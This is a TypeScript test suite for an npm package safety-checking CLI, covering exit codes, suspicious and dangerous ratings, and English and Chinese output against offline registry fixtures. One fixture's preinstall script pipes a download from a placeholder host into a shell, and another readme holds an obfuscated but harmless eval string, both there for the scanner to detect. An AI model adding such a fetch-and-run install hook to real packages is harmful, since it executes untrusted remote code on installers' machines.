import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import type { BatchPackageResult, CheckResult } from '../src/index.js';
import { registryMetadata, runOfflineCli } from './helpers/run-cli.js';
import { saveLastBatch } from '../src/cli/batch-history.js';

function metadata(name: string, manifest: Record<string, unknown> = {}) {
  return registryMetadata(name, ['1.0.0'], { manifest });
}

type CliRun = (args: string[]) => { stdout: string; stderr: string; status: number | null };

/** Exercise the real CLI and scanner, replacing only HTTP with fixed responses. */
function withRegistry(test: (run: CliRun, home: string) => void): void {
  const home = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-check-exit-'));
  try {
    const fixtures = {
      'safe-fixture': metadata('safe-fixture'),
      'safe-second': metadata('safe-second'),
      'safe-with-findings': {
        ...metadata('safe-with-findings', { _unexpected: 'fixture' }),
        readme: 'eval("\\x48\\x65\\x6c\\x6c\\x6f")',
      },
      'dangerous-fixture': metadata('dangerous-fixture', {
        scripts: { preinstall: 'curl https://payload.invalid/content | sh' },
      }),
      'incomplete-fixture': metadata('incomplete-fixture', {
        dist: { tarball: 'https://untrusted.invalid/package.tgz' },
      }),
      'broken-fixture': { ...metadata('broken-fixture'), 'dist-tags': { latest: '2.0.0' } },
    };
    test((args) => runOfflineCli(['--db', path.join(home, 'cache.db'), ...args], home, fixtures), home);
  } finally { rmSync(home, { recursive: true, force: true }); }
}

describe('check exit codes with offline registry fixtures', () => {
  it('keeps a saved suspicious result with partial coverage blocked in both output formats', () => {
    withRegistry((run, home) => {
      const initial = run(['check', 'safe-with-findings', '--json']);
      assert.equal(initial.status, 0);
      const result = JSON.parse(initial.stdout) as CheckResult;
      assert.ok(result.security.staticScan);
      const partial = { ...result.security.staticScan, contentScan: { status: 'partial' as const, archiveBytes: 200,
        unpackedBytes: 500, filesScanned: 2, filesSkipped: 1, integrityVerified: true, truncated: true } };
      saveLastBatch([{ name: result.packageName, ok: true,
        result: { ...result, security: { ...result.security, staticScan: partial } } }], path.join(home, '.npm-safe', 'last-batch.json'));
      for (const options of [[], ['--json']]) {
        const detail = run(['check', 'detail', '1', ...options]);
        assert.equal(detail.status, 1, detail.stderr);
        if (options.length) assert.equal(JSON.parse(detail.stdout).security.overallLevel, 'suspicious');
      }
    });
  });
  for (const locale of ['en', 'zh']) {
    it(`explains a suspicious result with HIGH findings in ${locale} without changing the score or exit codes`, () => {
      withRegistry((run) => {
        assert.equal(run(['lang', locale]).status, 0);
        const args = ['check', 'safe-with-findings'];
        const json = run([...args, '--json']);
        const report = JSON.parse(json.stdout) as CheckResult;
        assert.equal(json.status, 0, json.stderr);
        assert.equal(report.security.overallLevel, 'suspicious');
        assert.equal(report.security.overallScore, 82);
        assert.ok(report.security.staticScan?.findings.some((finding) => finding.severity === 'high'));

        const interpretation = locale === 'en' ? 'Interpretation:' : '结果说明：';
        const probability = locale === 'en' ? 'Scores are not safety probabilities' : '分数不是安全概率';
        const single = run(args);
        assert.equal(single.status, 0, single.stderr);
        assert.ok(single.stdout.includes('82/100'));
        assert.ok(single.stdout.includes('[HIGH] eval-obfuscation'));
        assert.ok(single.stdout.includes(interpretation));
        assert.ok(single.stdout.includes(probability));

        const batch = run([...args, 'safe-second']);
        assert.equal(batch.status, 0, batch.stderr);
        assert.ok(batch.stdout.includes('[suspicious] safe-with-findings@1.0.0 — 82/100'));
        assert.equal(batch.stdout.split(interpretation).length - 1, 1);
        assert.ok(batch.stdout.includes(probability));
      });
    });
  }

  for (const fixture of [
    { name: 'safe-fixture', level: 'safe', status: 0, args: [] },
    { name: 'dangerous-fixture', level: 'dangerous', status: 1, args: [] },
    { name: 'missing-fixture', level: 'unknown', status: 1, args: [] },
    { name: 'incomplete-fixture', level: 'unknown', status: 1, args: ['--deep'] },
  ]) {
    it(`preserves the single-package exit code for ${fixture.name} in JSON mode`, () => {
      withRegistry((run) => {
        const args = ['check', fixture.name, ...fixture.args];
        const json = run([...args, '--json']);
        const report = JSON.parse(json.stdout) as CheckResult;
        assert.equal(report.security.overallLevel, fixture.level);
        assert.equal(report.exists, fixture.name !== 'missing-fixture');
        assert.equal(json.status, fixture.status, json.stderr);
        assert.equal(run(args).status, fixture.status);
      });
    });
  }

  for (const fixture of [
    { name: 'safe-second', status: 0, ok: true, exists: true },
    { name: 'dangerous-fixture', status: 2, ok: true, exists: true },
    { name: 'missing-fixture', status: 2, ok: true, exists: false },
    { name: 'broken-fixture', status: 2, ok: false, exists: undefined },
  ]) {
    it(`preserves the batch exit code for ${fixture.name} in JSON mode`, () => {
      withRegistry((run) => {
        const args = ['check', 'safe-fixture', fixture.name];
        const json = run([...args, '--json']);
        const report = JSON.parse(json.stdout) as BatchPackageResult[];
        assert.equal(report.length, 2);
        assert.equal(report[1].ok, fixture.ok);
        assert.equal(report[1].result?.exists, fixture.exists);
        assert.equal(json.status, fixture.status, json.stderr);
        assert.equal(run(args).status, fixture.status);
      });
    });
  }

  it('retains failure status for a refreshed JSON check and its saved detail', () => {
    withRegistry((run) => {
      const refreshed = run(['check', 'dangerous-fixture', '--refresh', '--json']);
      const batch = JSON.parse(refreshed.stdout) as BatchPackageResult[];
      assert.equal(batch[0].result?.security.overallLevel, 'dangerous');
      assert.equal(refreshed.status, 2, refreshed.stderr);
      const detail = run(['check', 'detail', '1', '--json']);
      assert.equal((JSON.parse(detail.stdout) as CheckResult).security.overallLevel, 'dangerous');
      assert.equal(detail.status, 1, detail.stderr);
      assert.equal(run(['check', 'detail', '1']).status, 1);
    });
  });

  it('applies the same failure status to global JSON shorthand checks', () => {
    withRegistry((run) => {
      const result = run(['--json', 'dangerous-fixture']);
      assert.equal((JSON.parse(result.stdout) as CheckResult).security.overallLevel, 'dangerous');
      assert.equal(result.status, 1, result.stderr);
    });
  });
});
